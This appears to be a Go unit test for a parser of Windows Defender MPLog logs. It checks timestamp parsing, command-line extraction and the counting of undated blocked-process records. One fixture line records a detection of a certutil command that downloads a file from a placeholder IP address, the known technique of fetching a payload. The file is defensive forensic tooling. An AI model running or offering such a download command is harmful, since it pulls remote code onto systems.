package defendermplog

import (
	"testing"
	"time"
)

// A detection parses the MPLog UTC prefix into Timestamp while populating
// CommandLine from CmdLine: resources; undated coverage continues to count
// genuinely undated records such as blocked creations with inconsistent FILETIMEs.
func TestDetectionUTCPrefixAndUndatedCoverage(t *testing.T) {
	detLine := `2026-10-21T06:49:55.898 DETECTIONEVENT MPSOURCE_SYSTEM Trojan:Win32/Example.A CmdLine:cmd.exe /c certutil -urlcache -f http://192.0.2.1/p c:\p`
	blkLine := `2026-10-21T06:49:55.900 [RTP] Process creation blocked: ProcessName: cmd.exe, ProcessId: 1, ProcessCreationTime:134000000000000000, Parent Pid: 2, ParentProcessCreationTime:133900000000000000, Reason: 3`
	res, err := New().Parse(write(t, "MPLog-20261017-221630.log", enc16([]string{detLine, blkLine}, "\r\n", true)))
	if err != nil || len(res.Events) != 2 {
		t.Fatalf("events=%d err=%v", len(res.Events), err)
	}
	wantTS := time.Date(2026, 10, 21, 6, 49, 55, 898_000_000, time.UTC)
	if !res.Events[0].Timestamp.Equal(wantTS) || res.Events[0].Extra["timestamp_basis"] != "mplog_utc_prefix" {
		t.Fatalf("detection ts=%v basis=%q want %v", res.Events[0].Timestamp, res.Events[0].Extra["timestamp_basis"], wantTS)
	}
	if res.Events[0].CommandLine != `cmd.exe /c certutil -urlcache -f http://192.0.2.1/p c:\p` {
		t.Fatalf("detection CommandLine=%q", res.Events[0].CommandLine)
	}
	if !res.Events[1].Timestamp.IsZero() {
		t.Fatalf("inconsistent blocked event should stay undated, got %v", res.Events[1].Timestamp)
	}
	if res.Coverage.Undated != 1 {
		t.Fatalf("coverage.Undated=%d want 1", res.Coverage.Undated)
	}
}
